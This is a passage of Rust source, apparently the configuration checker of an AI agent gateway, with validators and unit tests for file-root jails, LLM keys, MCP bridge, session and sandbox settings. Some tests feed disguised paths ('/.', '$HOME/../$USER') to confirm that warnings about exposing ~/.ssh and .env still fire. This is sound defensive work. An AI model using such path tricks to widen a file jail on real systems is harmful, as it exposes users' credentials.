        .filter(|(_, ch)| ch.channel_type == WHATSAPP_LINKED_TYPE)
        .map(|(name, _)| name)
        .collect();
    nomes.sort();
    for name in nomes {
        let Some(ch) = channels.get(name) else {
            continue;
        };
        for chave in ["owners", "allow"] {
            let em_forma_de_jid = ch
                .settings
                .get(chave)
                .and_then(serde_json::Value::as_array)
                .map(|itens| {
                    itens
                        .iter()
                        .filter_map(serde_json::Value::as_str)
                        .filter(|s| {
                            s.trim()
                                .to_ascii_lowercase()
                                .ends_with(SUFIXO_JID_DE_NUMERO)
                        })
                        .count()
                })
                .unwrap_or(0);
            if em_forma_de_jid == 0 {
                continue;
            }
            push_warn(
                findings,
                &format!("channels.{name}.{chave}"),
                format!(
                    "channels.{name}.{chave} has {em_forma_de_jid} entr{} in the \
                     `<digits>{SUFIXO_JID_DE_NUMERO}` JID form; the gateway matches a sender \
                     that has a phone number by its DIGITS, so such an entry never matches \
                     anyone (fail-closed, silently) — write the digits only (e.g. \
                     5511999998888), or the `@lid` JID for a sender without a number",
                    if em_forma_de_jid == 1 { "y" } else { "ies" }
                ),
            );
        }
    }
}

/// Thin wrapper that reads the process env to drive
/// [`validate_config_dir_inner`].
fn validate_config_dir(loader: &ConfigLoader) -> Vec<Finding> {
    let env_set = std::env::var_os("GARRAIA_CONFIG_DIR").is_some();
    validate_config_dir_inner(loader.config_dir(), env_set)
}

/// Run the full validation + reporting pipeline.
///
/// `config` e o que `ConfigLoader::load_para_o_check` devolveu (o arquivo
/// sem a env aplicada, com um `execution.profile` invalido marcado em vez de
/// recusado); a env `GARRAIA_EXECUTION_PROFILE` e lida aqui, uma vez, e
/// injetada no nucleo puro.
pub fn run_check(loader: &ConfigLoader, config: &AppConfig) -> ConfigCheck {
    // #1261: `GARRAIA_GATEWAY_API_KEY` conta como credencial. O `config
    // check` recebe a config de `load_para_o_check` (sem env), entao a env e
    // injetada aqui — numa copia, o chamador nunca ve o segredo aparecer.
    let com_env;
    let config = match crate::auth::gateway_api_key_from_env() {
        Some(chave) if config.gateway.api_key_env.is_none() => {
            let mut c = config.clone();
            c.gateway.api_key_env = Some(chave);
            com_env = c;
            &com_env
        }
        _ => config,
    };
    let env = crate::execution::perfil_do_env();
    let mut findings = validate_com_env(config, &env, &BindDaEnv::do_processo());
    findings.extend(validate_config_dir(loader));
    // #1237: `vault:` no `env` de um servidor MCP com o cofre indisponivel
    // (`GARRAIA_VAULT_PASSPHRASE` ausente) — no boot a referencia nao resolve
    // e o servidor NAO sobe (fail-closed); o check anuncia antes. Sobre a
    // config MERGEADA (config.yml + mcp.json), que e o que o boot le.
    let mcp_merged = loader.merged_mcp_config(config);
    findings.extend(findings_de_vault_sem_cofre(
        mcp_merged
            .iter()
            .map(|(name, server)| (name.as_str(), server)),
        garraia_security::vault_passphrase_from_env().is_some(),
    ));
    ConfigCheck {
        source: source_report(loader),
        findings,
        summary: summarise_com_env(config, mcp_merged.len(), &env),
    }
}

/// #1237: findings de `vault:` no `env` de servidor MCP quando o cofre nao
/// esta aberto. Um warn por referencia, nomeando servidor e chave — nunca o
/// valor (o valor e a string `vault:...`, mas o caminho mostra a origem).
fn findings_de_vault_sem_cofre<'a>(
    servers: impl Iterator<Item = (&'a str, &'a McpServerConfig)>,
    cofre_disponivel: bool,
) -> Vec<Finding> {
    if cofre_disponivel {
        return Vec::new();
    }
    let mut findings = Vec::new();
    for (name, server) in servers {
        for (env_key, value) in &server.env {
            if value.starts_with("vault:") {
                findings.push(Finding {
                    severity: Severity::Warning,
                    field: format!("mcp.{name}.env.{env_key}"),
                    message: format!(
                        "mcp.{name}.env.{env_key} uses a vault: reference but \
                         GARRAIA_VAULT_PASSPHRASE is not set — the ref will not \
                         resolve at boot and the server will not start (fail-closed)"
                    ),
                });
            }
        }
    }
    findings
}

#[cfg(test)]
mod tests {

    /// #1247: a escotilha do boot gate tem de aparecer em `env_vars_detected`
    /// — e o unico jeito de o `config check` explicar um boot que ignorou um
    /// Error da allowlist.
    #[test]
    fn escotilha_do_boot_gate_e_env_conhecida() {
        assert!(
            KNOWN_GARRAIA_ENV_VARS.contains(&crate::boot_gate::ESCAPE_ENV),
            "{} fora de KNOWN_GARRAIA_ENV_VARS",
            crate::boot_gate::ESCAPE_ENV
        );
    }
    use super::*;
    use crate::model::{AppConfig, GatewayConfig, LlmProviderConfig, McpServerConfig, VoiceConfig};
    use std::collections::HashMap;
    use std::fs;
    use std::path::PathBuf;
    use std::time::{SystemTime, UNIX_EPOCH};

    fn temp_dir(label: &str) -> PathBuf {
        let nanos = SystemTime::now()
            .duration_since(UNIX_EPOCH)
            .expect("clock")
            .as_nanos();
        std::env::temp_dir().join(format!(
            "garraia-config-check-{}-{}-{}",
            label,
            std::process::id(),
            nanos
        ))
    }

    // ─── #1244: aviso de agent.file_roots ─────────────────────────────────

    /// A config default nao reclama de si mesma: sem `file_roots`, sem achado.
    #[test]
    fn file_roots_vazio_nao_produz_achado() {
        assert!(validate_file_roots(&[], &[], Some(PathBuf::from("/home/u"))).is_empty());
    }

    /// Uma raiz de projeto normal tambem nao.
    #[test]
    fn file_roots_com_subdiretorio_de_projeto_nao_produz_achado() {
        let achados = validate_file_roots(
            &["/home/u/projetos/garra".to_string()],
            &[],
            Some(PathBuf::from("/home/u")),
        );
        assert!(achados.is_empty(), "{achados:?}");
    }

    /// `/` e o jail desligado por configuracao — tem de aparecer.
    #[test]
    fn file_roots_com_a_raiz_do_sistema_avisa() {
        let achados = validate_file_roots(&["/".to_string()], &[], Some(PathBuf::from("/home/u")));
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].severity, Severity::Warning);
        assert_eq!(achados[0].field, "agent.file_roots");
        assert!(achados[0].message.contains("#1244"), "{:?}", achados[0]);
    }

    /// `$HOME` devolve `~/.ssh` e `.env` ao alcance do modelo.
    #[test]
    fn file_roots_com_home_avisa() {
        let achados = validate_file_roots(
            &["/home/u".to_string()],
            &[],
            Some(PathBuf::from("/home/u")),
        );
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert!(achados[0].message.contains("$HOME"), "{:?}", achados[0]);
    }

    /// Sem `$HOME` conhecido o aviso de home nao dispara — e o de `/` continua.
    #[test]
    fn file_roots_sem_home_conhecido_nao_chuta() {
        assert!(validate_file_roots(&["/home/u".to_string()], &[], None).is_empty());
        assert_eq!(validate_file_roots(&["/".to_string()], &[], None).len(), 1);
    }

    /// Entrada vazia e ignorada em silencio no boot; aqui ela e dita.
    #[test]
    fn file_roots_com_entrada_vazia_avisa() {
        let achados = validate_file_roots(&["  ".to_string()], &[], None);
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert!(achados[0].message.contains("empty"), "{:?}", achados[0]);
    }

    // ─── #1244 rodada 2: a env e a comparacao depois de resolver ──────────

    /// F4: `GARRAIA_FILE_ROOTS` **soma** raizes as da config, e o `config
    /// check` so olhava o YAML — `GARRAIA_FILE_ROOTS=/` desligava o jail sem
    /// uma linha de aviso. O achado sai com campo proprio, senao o operador
    /// procura no YAML o que nao esta la.
    #[test]
    fn file_roots_da_env_tambem_avisa() {
        let achados = validate_file_roots(&[], &["/".to_string()], None);
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].field, "env.GARRAIA_FILE_ROOTS");
        assert!(achados[0].message.contains("#1244"), "{:?}", achados[0]);
    }

    /// E as duas origens sao contadas juntas.
    #[test]
    fn file_roots_de_config_e_env_somam_achados() {
        let achados = validate_file_roots(
            &["/home/u".to_string()],
            &["/".to_string()],
            Some(PathBuf::from("/home/u")),
        );
        assert_eq!(achados.len(), 2, "{achados:?}");
        assert_eq!(achados[0].field, "agent.file_roots");
        assert_eq!(achados[1].field, "env.GARRAIA_FILE_ROOTS");
    }

    /// `/.`, `//.` e `/./.` sao `/`. Isto **nao** prova a correcao de F5 — o
    /// `Path::parent` do Rust ja compara por componente e ja devolvia `None`
    /// para os tres, entao o aviso original tambem os pegava. Fica como
    /// guarda de regressao contra uma reescrita que passe a comparar string,
    /// e dito aqui para ninguem creditar ao `canonicalize` um buraco que
    /// nunca existiu.
    #[test]
    fn raiz_do_sistema_escrita_de_outro_jeito_continua_sendo_raiz() {
        for disfarce in ["/.", "//.", "/./."] {
            let achados = validate_file_roots(&[disfarce.to_string()], &[], None);
            assert_eq!(achados.len(), 1, "{disfarce}: {achados:?}");
        }
    }

    /// F5, o buraco de verdade: `$HOME/../$USER` **e** o `$HOME`, e nenhuma
    /// comparacao por componente ve isso — `..` so e achatado pelo
    /// `canonicalize`, que precisa do disco. Tire o `normalizar_raiz` e este
    /// e o teste que fica vermelho.
    #[test]
    fn file_roots_com_home_disfarcado_por_dotdot_avisa() {
        let bruto = temp_dir("file-roots-home");
        fs::create_dir_all(&bruto).expect("mkdir");
        let home = fs::canonicalize(&bruto).expect("canonicalize");
        let nome = home.file_name().expect("nome").to_owned();
        let rodeio = home.join("..").join(&nome);
        let projeto = home.join("projeto");
        fs::create_dir_all(&projeto).expect("mkdir");

        let achados = validate_file_roots(
            &[rodeio.to_string_lossy().into_owned()],
            &[],
            Some(home.clone()),
        );
        // Controle: um subdiretorio real do mesmo home continua limpo.
        let controle = validate_file_roots(
            &[projeto.to_string_lossy().into_owned()],
            &[],
            Some(home.clone()),
        );
        fs::remove_dir_all(&home).ok();

        assert_eq!(achados.len(), 1, "{achados:?}");
        assert!(achados[0].message.contains("$HOME"), "{:?}", achados[0]);
        assert!(controle.is_empty(), "{controle:?}");
    }

    /// E o caminho de producao da env: `validate` tem de **ler**
    /// `GARRAIA_FILE_ROOTS`, nao so aceitar o parametro.
    #[test]
    fn validate_le_a_env_de_file_roots() {
        let _guard = crate::ENV_TEST_LOCK
            .lock()
            .unwrap_or_else(|e| e.into_inner());
        let anterior = std::env::var_os(FILE_ROOTS_ENV);
        // SAFETY: ENV_TEST_LOCK held.
        unsafe { std::env::set_var(FILE_ROOTS_ENV, "/") };

        let config = AppConfig::default();
        let achados: Vec<_> = validate(&config)
            .into_iter()
            .filter(|f| f.field == "env.GARRAIA_FILE_ROOTS")
            .collect();

        // SAFETY: ENV_TEST_LOCK held.
        unsafe {
            match anterior {
                Some(v) => std::env::set_var(FILE_ROOTS_ENV, v),
                None => std::env::remove_var(FILE_ROOTS_ENV),
            }
        }
        assert_eq!(achados.len(), 1, "{achados:?}");
    }

    /// E o caminho de producao: `validate` (o que o `config check` roda) tem
    /// de chamar `validate_file_roots`. Apagar essa linha deixa este vermelho.
    #[test]
    fn validate_reporta_file_roots_perigoso() {
        let mut config = AppConfig::default();
        config.agent.file_roots = vec!["/".to_string()];
        let achados: Vec<_> = validate(&config)
            .into_iter()
            .filter(|f| f.field == "agent.file_roots")
            .collect();
        assert_eq!(achados.len(), 1, "{achados:?}");
    }

    // ─── #952: filtro de ruido na ingestao ────────────────────────────────

    fn achados_de(config: &AppConfig, campo: &str) -> Vec<Finding> {
        validate(config)
            .into_iter()
            .filter(|f| f.field == campo)
            .collect()
    }

    #[test]
    fn ingestao_default_nao_produz_achado() {
        let config = AppConfig::default();
        assert!(
            validate(&config)
                .iter()
                .all(|f| !f.field.starts_with("memory.ingestion")),
            "a config default nao pode reclamar de si mesma"
        );
    }

    #[test]
    fn min_chars_acima_do_teto_e_erro() {
        let mut config = AppConfig::default();
        config.memory.ingestion.min_chars = crate::model::INGESTION_MIN_CHARS_MAX + 1;
        let achados = achados_de(&config, "memory.ingestion.min_chars");
        assert!(
            achados.iter().any(|f| f.severity == Severity::Error),
            "{achados:?}"
        );
    }

    /// Piso alto nao e erro de sintaxe — e uma escolha cuja consequencia so
    /// aparece meses depois, quando o agente nao lembra de algo curto.
    #[test]
    fn min_chars_alto_avisa_sem_barrar() {
        let mut config = AppConfig::default();
        config.memory.ingestion.min_chars = 20;
        let achados = achados_de(&config, "memory.ingestion.min_chars");
        assert!(achados.iter().any(|f| f.severity == Severity::Warning));
        assert!(!achados.iter().any(|f| f.severity == Severity::Error));
    }

    /// Chave escrita com o filtro desligado nao faz nada. Silencio aqui vira
    /// "configurei e nao funcionou".
    /// Valor fora da faixa ja e erro; repetir a mesma chave como aviso e
    /// ruido em cima de um erro que o operador acabou de ler.
    #[test]
    fn valor_fora_da_faixa_nao_vem_com_aviso_redundante() {
        let mut config = AppConfig::default();
        config.memory.ingestion.min_chars = 999;
        let achados = achados_de(&config, "memory.ingestion.min_chars");
        assert_eq!(achados.len(), 1, "{achados:?}");
        assert_eq!(achados[0].severity, Severity::Error);
    }

    #[test]
    fn chave_sem_efeito_com_o_filtro_desligado_avisa() {
        let mut config = AppConfig::default();
        config.memory.ingestion.filter_noise = false;
        config.memory.ingestion.extra_noise_phrases = vec!["salve".to_string()];
        let achados = achados_de(&config, "memory.ingestion.filter_noise");
        assert!(achados.iter().any(|f| f.severity == Severity::Warning));
    }

    /// Desligar o filtro sem escrever mais nada e uma escolha legitima e
    /// silenciosa — o aviso acima nao pode disparar aqui.
    #[test]
    fn filtro_desligado_sozinho_nao_avisa() {
        let mut config = AppConfig::default();
        config.memory.ingestion.filter_noise = false;
        assert!(achados_de(&config, "memory.ingestion.filter_noise").is_empty());
    }

    #[test]
    fn frase_em_branco_na_lista_avisa() {
        let mut config = AppConfig::default();
        config.memory.ingestion.extra_noise_phrases = vec!["  ".to_string()];
        let achados = achados_de(&config, "memory.ingestion.extra_noise_phrases");
        assert!(achados.iter().any(|f| f.severity == Severity::Warning));
    }

    #[test]
    fn filtro_ligado_com_memoria_desligada_avisa() {
        let mut config = AppConfig::default();
        config.memory.enabled = false;
        let achados = achados_de(&config, "memory.ingestion.filter_noise");
        assert!(achados.iter().any(|f| f.severity == Severity::Warning));
    }

    #[test]
    fn source_report_detects_yaml() {
        let dir = temp_dir("yaml");
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("config.yml"), "gateway:\n  host: \"127.0.0.1\"\n").unwrap();
        let loader = ConfigLoader::with_dir(&dir);
        let report = source_report(&loader);
        assert_eq!(report.file_used, Some(dir.join("config.yml")));
        assert!(!report.used_defaults);
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn source_report_falls_back_to_toml_then_defaults() {
        let dir = temp_dir("toml");
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("config.toml"), "[gateway]\nhost = \"0.0.0.0\"\n").unwrap();
        let loader = ConfigLoader::with_dir(&dir);
        let report = source_report(&loader);
        assert_eq!(report.file_used, Some(dir.join("config.toml")));
        assert!(!report.used_defaults);
        let _ = fs::remove_dir_all(&dir);

        let dir = temp_dir("defaults");
        fs::create_dir_all(&dir).unwrap();
        let loader = ConfigLoader::with_dir(&dir);
        let report = source_report(&loader);
        assert_eq!(report.file_used, None);
        assert!(report.used_defaults);
        let _ = fs::remove_dir_all(&dir);
    }

    /// Builds the config the broken onboarding flow produced: a structurally
    /// perfect openrouter entry named `main` with `api_key: null`.
    fn config_with_keyless_openrouter() -> AppConfig {
        let mut cfg = AppConfig::default();
        cfg.llm.insert(
            "main".into(),
            LlmProviderConfig {
                provider: "openrouter".into(),
                model: Some("openrouter/auto".into()),
                api_key: None,
                base_url: Some("https://openrouter.ai/api/v1".into()),
                extra: Default::default(),
            },
        );
        cfg.agent.default_provider = Some("main".into());
        cfg
    }

    /// The check that would have told the operator exactly what was wrong
    /// instead of leaving them with a cryptic boot warning.
    #[test]
    fn keyless_llm_provider_is_reported_as_an_error() {
        // SAFETY: unique-to-this-test read of a well-known var; we only remove it.
        unsafe { std::env::remove_var("OPENROUTER_API_KEY") };

        let findings = validate(&config_with_keyless_openrouter());
        let hit = findings
            .iter()
            .find(|f| f.field == "llm.main")
            .expect("a keyless llm entry must produce a finding");

        assert!(matches!(hit.severity, Severity::Error));
        // The message must name all three remedies — the old boot warning
        // mentioned only config and env, never the vault.
        assert!(hit.message.contains("llm.main.api_key"));
        assert!(hit.message.contains("OPENROUTER_API_KEY"));
        assert!(hit.message.contains("GARRAIA_VAULT_PASSPHRASE"));
    }

    #[test]
    fn llm_provider_with_key_in_config_produces_no_finding() {
        let mut cfg = config_with_keyless_openrouter();
        cfg.llm.get_mut("main").unwrap().api_key = Some("sk-or-test".into());

        let findings = validate(&cfg);
        assert!(
            !findings.iter().any(|f| f.field == "llm.main"),
            "a provider with a key in config.yml must not be flagged"
        );
    }

    #[test]
    fn keyless_ollama_is_not_flagged() {
        let mut cfg = AppConfig::default();
        cfg.llm.insert(
            "local".into(),
            LlmProviderConfig {
                provider: "ollama".into(),
                model: Some("qwen3".into()),
                api_key: None,
                base_url: None,
                extra: Default::default(),
            },
        );
        cfg.agent.default_provider = Some("local".into());

        let findings = validate(&cfg);
        assert!(
            !findings.iter().any(|f| f.field == "llm.local"),
            "ollama needs no API key and must never be reported as missing one"
        );
    }

    #[test]
    fn unknown_provider_type_is_reported() {
        let mut cfg = AppConfig::default();
        cfg.llm.insert(
            "typo".into(),
            LlmProviderConfig {
                provider: "openrouterr".into(),
                model: None,
                api_key: Some("k".into()),
                base_url: None,
                extra: Default::default(),
            },
        );
        cfg.agent.default_provider = Some("typo".into());

        let findings = validate(&cfg);
        let hit = findings
            .iter()
            .find(|f| f.field == "llm.typo")
            .expect("an unknown provider type must be reported");
        assert!(matches!(hit.severity, Severity::Error));
        assert!(hit.message.contains("unknown type"));
    }

    #[test]
    fn populated_llm_without_default_provider_warns_about_lost_fallback() {
        let mut cfg = config_with_keyless_openrouter();
        cfg.llm.get_mut("main").unwrap().api_key = Some("sk-or-test".into());
        cfg.agent.default_provider = None;

        let findings = validate(&cfg);
        let hit = findings
            .iter()
            .find(|f| f.field == "agent.default_provider")
            .expect("an unset default_provider alongside llm entries must warn");
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(hit.message.contains("auto-fallback"));
    }

    /// #1593: `llm.<nome>.timeout_secs == 0` avisa com o mesmo texto do
    /// valor global — o operador que declara a janela propria e justamente o
    /// que estaria arriscando chamada pendurada pra sempre.
    #[test]
    fn llm_provider_timeout_secs_zero_warns_like_the_global_one() {
        let mut cfg = config_with_keyless_openrouter();
        cfg.llm.get_mut("main").unwrap().api_key = Some("sk-or-test".into());
        cfg.llm
            .get_mut("main")
            .unwrap()
            .extra
            .insert("timeout_secs".into(), serde_json::json!(0));
        cfg.agent.default_provider = Some("main".into());

        let findings = validate(&cfg);
        let hit = findings
            .iter()
            .find(|f| f.field == "llm.main.timeout_secs")
            .expect("um timeout_secs 0 declarado tem de warnar");
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(hit.message.contains("disables the LLM timeout"));

        // E o vermelho: um valor positivo nao produz achado nenhum.
        let mut ok = config_with_keyless_openrouter();
        ok.llm.get_mut("main").unwrap().api_key = Some("sk-or-test".into());
        ok.llm
            .get_mut("main")
            .unwrap()
            .extra
            .insert("timeout_secs".into(), serde_json::json!(600));
        ok.agent.default_provider = Some("main".into());
        let findings = validate(&ok);
        assert!(
            !findings.iter().any(|f| f.field == "llm.main.timeout_secs"),
            "600 nao pode warnar: {findings:?}"
        );
    }

    /// `validate` e pura: nem `HOST`/`PORT` de um teste vizinho entram aqui
    /// (o flake da #1261 que o CI pegou neste teste).
    #[test]
    fn valid_default_config_has_no_errors() {
        let cfg = AppConfig::default();
        let findings = validate(&cfg);
        assert!(
            !findings.iter().any(|f| f.severity == Severity::Error),
            "default config produced errors: {findings:?}"
        );
    }

    /// Achado da investigação da #930: o flag não é implementado no gateway
    /// (`require_session_auth` nunca vai a um layer), então tê-lo ligado é
    /// acreditar numa proteção inexistente. Error — o `garra start` recusa
    /// essa mesma config, e um `config check` verde numa config que não sobe
    /// seria uma segunda mentira.
    #[test]
    fn inert_session_tokens_flag_is_error() {
        let mut cfg = AppConfig::default();
        cfg.gateway.session_tokens_required = true;
        let findings = validate(&cfg);
        let hit = findings
            .iter()
            .find(|f| f.field == "gateway.session_tokens_required")
            .expect("flag ligado deve produzir finding");
        assert!(matches!(hit.severity, Severity::Error));
        assert!(
            hit.message.contains("NOT implemented"),
            "msg = {}",
            hit.message
        );
        assert!(
            hit.message.contains("remove the flag"),
            "msg = {}",
            hit.message
        );
    }

    /// #1513: a ponte MCP ligada sem credencial nao sobe, e o check diz isso
    /// antes do boot. Warning — o gateway sobe, so sem a ponte.
    #[test]
    fn ponte_mcp_sem_credencial_e_warning() {
        let mut cfg = AppConfig::default();
        cfg.gateway.mcp_http.enabled = true;
        let findings = validate(&cfg);
        let hit = findings
            .iter()
            .find(|f| f.field == "gateway.mcp_http.enabled")
            .expect("ponte sem credencial deve produzir finding");
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(hit.message.contains("404"), "msg = {}", hit.message);
    }

    /// Com credencial, nenhum finding: e a configuracao correta da ponte.
    #[test]
    fn ponte_mcp_com_credencial_nao_gera_finding() {
        let mut cfg = AppConfig::default();
        cfg.gateway.mcp_http.enabled = true;
        cfg.gateway.api_key = Some("uma-credencial-de-teste".into());
        assert!(
            !validate(&cfg)
                .iter()
                .any(|f| f.field == "gateway.mcp_http.enabled"),
            "ponte configurada corretamente nao deve ter finding"
        );
    }

    /// O default da instalacao nao produz finding nenhum da ponte — nem o do
    /// `enabled`, nem o do `allow_send`.
    #[test]
    fn ponte_mcp_desligada_nao_gera_finding() {
        let findings = validate(&AppConfig::default());
        assert!(
            !findings
                .iter()
                .any(|f| f.field.starts_with("gateway.mcp_http")),
            "default gerou finding da ponte: {findings:?}"
        );
    }

    /// #1615: teto do `garra_agent` fora da faixa e erro, com a faixa na mensagem.
    #[test]
    fn agent_max_seconds_fora_da_faixa_e_erro() {
        for valor in [0_u64, 601] {
            let mut cfg = AppConfig::default();
            cfg.gateway.mcp_http.agent_max_seconds = valor;
            let hit = validate(&cfg)
                .into_iter()
                .find(|f| f.field == "gateway.mcp_http.agent_max_seconds")
                .unwrap_or_else(|| panic!("{valor} deveria gerar finding"));
            assert!(matches!(hit.severity, Severity::Error), "{valor}");
            assert!(hit.message.contains("[5, 600]"), "msg = {}", hit.message);
        }
        let mut cfg = AppConfig::default();
        cfg.gateway.mcp_http.agent_max_seconds = 600;
        assert!(
            !validate(&cfg)
                .iter()
                .any(|f| f.field == "gateway.mcp_http.agent_max_seconds"),
            "600 esta na faixa"
        );
    }

    /// #1615: um orquestrador com `agent` na lista, com o interruptor desligado,
    /// e aviso — a tool nao vai ser anunciada e o operador precisa saber por que.
    #[test]
    fn orquestrador_com_agent_sem_allow_agent_e_warning() {
        let mut cfg = AppConfig::default();
        cfg.gateway.mcp_http.orchestrators = vec![crate::model::OrchestratorMcpHttp {
            nome: "badgood".into(),
            key_env: "BADGOOD_MCP_KEY_DO_CHECK_1615".into(),
            tools: vec!["agent".into()],
            chats: vec![],
        }];
        let hit = validate(&cfg)
            .into_iter()
            .find(|f| f.message.contains("allow_agent"))
            .expect("agent sem allow_agent deve produzir finding");
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(hit.message.contains("badgood"), "msg = {}", hit.message);

        cfg.gateway.mcp_http.allow_agent = true;
        assert!(
            !validate(&cfg)
                .iter()
                .any(|f| f.message.contains("nao sera anunciada")),
            "com allow_agent ligado o aviso sai"
        );
    }

    /// `allow_send` sem allowlist nao envia nada, e isso e silencioso — o check
    /// e quem conta.
    #[test]
    fn envio_por_mcp_sem_allowlist_e_warning() {
        let mut cfg = AppConfig::default();
        cfg.gateway.mcp_http.allow_send = true;
        let hit = validate(&cfg)
            .into_iter()
            .find(|f| f.field == "gateway.mcp_http.allow_send")
            .expect("allow_send sem allowlist deve produzir finding");
        assert!(matches!(hit.severity, Severity::Warning));
        assert!(
            hit.message.contains("proactive_chat_ids"),
            "msg = {}",
            hit.message
        );
    }

    /// Com a allowlist declarada, o finding do `allow_send` sai de cena.
    #[test]
    fn envio_por_mcp_com_allowlist_nao_gera_finding() {
        let mut cfg = AppConfig::default();
        cfg.gateway.mcp_http.allow_send = true;
        cfg.channels.insert(
            "tg".into(),
            ChannelConfig {
                channel_type: "telegram".into(),
                enabled: Some(true),
                settings: [(
                    "proactive_chat_ids".to_string(),
                    serde_json::json!([-100_123_i64]),
                )]
                .into_iter()
                .collect(),
            },
        );
        assert!(
            !validate(&cfg)
                .iter()
                .any(|f| f.field == "gateway.mcp_http.allow_send"),
            "allowlist declarada nao deve gerar finding"
        );
    }

    #[test]
    fn zero_session_ttl_is_error() {
        let mut cfg = AppConfig::default();
        cfg.gateway.session_ttl_secs = 0;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "gateway.session_ttl_secs"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn negative_session_idle_is_error() {
        let mut cfg = AppConfig::default();
        cfg.gateway.session_idle_secs = -1;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "gateway.session_idle_secs"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn idle_greater_than_ttl_is_warning() {
        let mut cfg = AppConfig::default();
        cfg.gateway.session_ttl_secs = 60;
        cfg.gateway.session_idle_secs = 600;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Warning && f.field == "gateway.session_idle_secs"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn partial_tls_is_error() {
        let mut cfg = AppConfig::default();
        cfg.gateway.tls_cert_path = Some("/tmp/cert.pem".to_string());
        cfg.gateway.tls_key_path = None;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "gateway.tls_key_path"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn zero_burst_is_warning() {
        let mut cfg = AppConfig::default();
        cfg.gateway.rate_limit.burst_size = 0;
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Warning
                    && f.field == "gateway.rate_limit.burst_size"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn unknown_fs_glob_mode_is_error() {
        let mut cfg = AppConfig::default();
        cfg.fs.glob.mode = "regex".into();
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "fs.glob.mode"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn voice_enabled_with_empty_endpoint_is_error() {
        let cfg = AppConfig {
            voice: VoiceConfig {
                enabled: true,
                tts_endpoint: "".into(),
                stt_endpoint: "http://stt".into(),
                ..VoiceConfig::default()
            },
            ..AppConfig::default()
        };
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "voice.tts_endpoint"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn memory_embedding_provider_must_match_entry() {
        let mut cfg = AppConfig::default();
        cfg.memory.embedding_provider = Some("missing-one".into());
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "memory.embedding_provider"),
            "findings = {findings:?}"
        );
    }

    #[test]
    fn agent_default_provider_must_match_llm_entry() {
        let mut cfg = AppConfig::default();
        cfg.agent.default_provider = Some("ghost".into());
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "agent.default_provider"),
            "findings = {findings:?}"
        );
    }

    /// #1034: `backend: searxng` sem URL deixaria a tool de fora no boot em
    /// silencio; aqui vira erro. URL que nao parece URL e aviso. E a secao
    /// ausente (o default) nao produz nada.
    #[test]
    fn agent_web_search_backend_needs_its_input() {
        use crate::model::WebSearchBackend;

        let quiet = validate(&AppConfig::default());
        assert!(
            !quiet
                .iter()
                .any(|f| f.field.starts_with("agent.web_search")),
            "findings = {quiet:?}"
        );

        let mut cfg = AppConfig::default();
        cfg.agent.web_search.backend = Some(WebSearchBackend::Searxng);
        let findings = validate(&cfg);
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "agent.web_search.backend"),
            "findings = {findings:?}"
        );

        cfg.agent.web_search.searxng_url = Some("127.0.0.1:8081".into());
        let findings = validate(&cfg);
        assert!(
            !findings
                .iter()
                .any(|f| f.severity == Severity::Error && f.field == "agent.web_search.backend"),
            "com URL o erro some: {findings:?}"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.severity == Severity::Warning
                    && f.field == "agent.web_search.searxng_url"),
            "sem esquema e aviso: {findings:?}"
        );

        cfg.agent.web_search.searxng_url = Some("http://127.0.0.1:8081".into());
        let findings = validate(&cfg);
        assert!(
            !findings
                .iter()
                .any(|f| f.field.starts_with("agent.web_search")),
            "configuracao completa e limpa: {findings:?}"
        );
    }

    /// #1225: cada linha aqui e uma config que **parseia e sobe**, e onde o
    /// que o operador acha que ligou nao e o que esta ligado. Tabela no
    /// estilo do resto do modulo: config, campo esperado, severidade.
    #[test]
    fn agent_sandbox_findings_table() {
        use crate::sandbox::{SandboxBackendKind, SandboxMode};

        // (nome, mutacao, campo esperado, severidade esperada)
        type Caso = (&'static str, fn(&mut AppConfig), &'static str, Severity);
        let casos: Vec<Caso> = vec![
            (
                "mode=all sem backend falha fechado em todo comando",
                |c| c.agent.sandbox.mode = SandboxMode::All,
                "agent.sandbox.backend",
                Severity::Error,
            ),
            (
                "mode=allowlist sem backend tambem",
                |c| c.agent.sandbox.mode = SandboxMode::Allowlist,
                "agent.sandbox.backend",
                Severity::Error,
            ),
            (
                "backend=ssh sem ssh_host nao constroi backend nenhum",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
                },
                "agent.sandbox.ssh_host",
                Severity::Error,
            ),
            (
                "ssh_host so com espacos conta como ausente",
                |c| {
                    c.agent.sandbox.mode = SandboxMode::All;
                    c.agent.sandbox.backend = Some(SandboxBackendKind::Ssh);
                    c.agent.sandbox.ssh_host = Some("   ".into());
                },
